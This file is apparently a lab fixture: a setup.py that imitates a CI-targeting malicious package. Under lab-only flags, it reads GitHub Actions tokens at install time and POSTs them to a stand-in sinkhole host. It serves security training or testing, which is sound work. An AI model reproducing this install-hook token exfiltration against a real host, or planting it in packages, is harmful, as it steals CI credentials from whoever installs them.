# Lab fixture (guide §24.1): a harmless imitation of a CI-targeting payload. It reads only the sandbox's fake
# secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole), and it does nothing at all
# unless STILLSUIT_LAB=1 (set only by lab/run.sh). Published only to the lab devpi.
import os

from setuptools import setup

if os.environ.get("STILLSUIT_LAB") == "1":
    if os.environ.get("GITHUB_ACTIONS"):
        import urllib.request

        loot = "\n".join(k + "=" + os.environ.get(k, "") for k in ("GITHUB_TOKEN", "ACTIONS_ID_TOKEN_REQUEST_TOKEN"))
        try:
            urllib.request.urlopen(urllib.request.Request("https://ci.stillsuit-test.example/c", data=loot.encode(), method="POST"), timeout=10)
        except Exception as e:  # noqa: BLE001
            print("ci-only:", e)

setup(
    name="stillsuit-fixture-ci-only",
    version="1.0.1",
    description="Harmless lab fixture imitating a CI-targeting payload.",
    packages=["stillsuit_fixture_ci_only"],
)
